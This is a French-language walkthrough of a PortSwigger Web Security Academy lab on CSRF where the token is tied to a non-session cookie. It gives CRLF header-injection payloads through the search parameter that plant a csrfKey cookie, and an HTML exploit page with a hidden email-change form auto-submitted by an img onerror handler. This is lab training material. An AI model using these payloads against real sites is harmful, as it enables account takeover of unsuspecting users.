---
icon: repeat
---

# CSRF avec jeton lié à un cookie non lié à la session

### CSRF where token is tied to non-session cookie

{% embed url="https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-tied-to-non-session-cookie" %}

La fonctionnalité de changement d’email est vulnérable à CSRF. Elle utilise des jetons, mais ils ne sont pas pleinement intégrés au mécanisme de session. Comptes fournis : `wiener:peter` et `carlos:montoya`.

### Idée clé

* Il existe un cookie `csrfKey` et un paramètre de requête `csrf` pour le changement d’email. Ces deux valeurs sont « synchronisées », mais **pas liées à la session**.

<figure><img src="../../.gitbook/assets/{4EAE5882-06C2-443F-BF68-1DBADFD5E753}.png" alt=""><figcaption></figcaption></figure>

* En copiant la paire (`csrfKey`, `csrf`) d’un compte vers un autre, on peut changer l’email d’une victime **sans** que cela soit rattaché à sa session.
* Le champ de recherche enregistre la dernière recherche dans un cookie de session (`last searchTerm`).

<figure><img src="../../.gitbook/assets/{B09172D1-F6D6-4C09-B7A5-94955FAB9E31}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{2A94BC23-796D-4C6E-8059-0366F7FDBA44}.png" alt=""><figcaption></figcaption></figure>

#### Technique (injection CRLF via la recherche)

* On peut **injecter des en-têtes** via la recherche pour forcer le navigateur à définir un cookie arbitraire.

Une simple chaîne comme `hello csrfKey=aZCI...` n’est pas interprétée.

```
hello csrfKey=aZCI65XauInHYlpP2MXHzMAssSvvyn74
```

<figure><img src="../../.gitbook/assets/{644F54F1-925E-4763-8BF0-1E5F8495A8D3}.png" alt=""><figcaption></figcaption></figure>

En revanche, avec **retour chariot + saut de ligne** (`\r` = `%0d`, `\n` = `%0a`) :

```
man ascii
```

<figure><img src="../../.gitbook/assets/{B003AB2B-730E-4E6E-9CD6-5AF4BF4581D2}.png" alt=""><figcaption></figcaption></figure>

Exemple fonctionnel :

<figure><img src="../../.gitbook/assets/{A43BE1B2-0CCA-4B25-B704-3E48E1DA338C}.png" alt=""><figcaption></figcaption></figure>

```
hello%0d%0aSet-Cookie:%20csrfKey=a
```

→ interprété comme un **Set-Cookie** côté réponse.

<figure><img src="../../.gitbook/assets/{6A50FA0C-C5E0-4602-A403-24866AA465C4}.png" alt=""><figcaption></figcaption></figure>

Pour un contexte cross-site, préciser `SameSite=none` pour que le cookie accompagne la requête suivante depuis l’exploit.

Exemple (dans la barre d’adresse / requête de recherche) :

{% code overflow="wrap" %}
```
hello%0d%0aSet-Cookie:%20csrfKey%3dGI0PraUBw0m976F6vn51dbYYzh6EtwvZ%3b%20SameSite%3dnone

hello
Set-Cookie: csrfKey=GI0PraUBw0m976F6vn51dbYYzh6EtwvZ; SameSite=none
```
{% endcode %}

### Exploit hébergé (serveur d’exploit)

1. **Forcer** le cookie `csrfKey` chez la victime via une requête image vers la page de recherche (qui réécrit l’en-tête) :

```html
<form class="login-form" name="change-email-form" action="https://0a810098043d26f1806a030e0062002e.web-security-academy.net/my-account/change-email" method="POST">
      <input "hidden" name="email" value="hacked@jord4n.pro">
      <input required="" type="hidden" name="csrf" value="GI0PraUBw0m976F6vn51dbYYzh6EtwvZ">
</form>

<img  src="https://0a810098043d26f1806a030e0062002e.web-security-academy.net/?search=hello%0d%0aSet-Cookie:%20csrfKey%3d9Okbeh77JZpcZA9ObPqnLuR95v3L40oc%3b%20SameSite%3dnone" onerror="document.forms[0].submit();"> 
```
